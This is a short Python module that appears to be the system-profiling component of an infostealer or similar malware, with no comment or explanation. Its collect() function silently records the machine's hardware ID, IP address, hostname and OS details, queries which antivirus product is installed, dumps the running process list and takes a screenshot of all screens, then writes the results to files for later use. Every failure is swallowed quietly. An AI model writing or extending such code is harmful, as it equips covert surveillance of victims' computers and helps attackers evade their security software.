import os, platform, subprocess, json
from common.utils import hwid, get_ip

def collect(out_dir: str):
    info = {
        "hwid": hwid(),
        "ip": get_ip(),
        "os": platform.platform(),
        "cpu": platform.processor(),
        "hostname": platform.node(),
    }
    try:
        info["gpu"] = subprocess.run(
            ["powershell", "-NoProfile", "-Command",
             "Get-CimInstance Win32_VideoController | Select-Object -ExpandProperty Name"],
            capture_output=True, text=True, timeout=15).stdout.strip()
    except Exception:
        pass
    try:
        info["av"] = subprocess.run(
            ["powershell", "-NoProfile", "-Command",
             "Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | Select-Object -ExpandProperty displayName"],
            capture_output=True, text=True, timeout=15).stdout.strip()
    except Exception:
        pass
    try:
        info["processes"] = subprocess.run(
            ["tasklist"], capture_output=True, text=True, timeout=15).stdout[:100000]
    except Exception:
        pass
    try:
        from PIL import ImageGrab
        img = ImageGrab.grab(all_screens=True)
        img.save(os.path.join(out_dir, "screenshot.jpg"), "JPEG", quality=70)
    except Exception:
        pass
    with open(os.path.join(out_dir, "system.json"), "w", encoding="utf-8") as f:
        json.dump(info, f, indent=2, ensure_ascii=False)
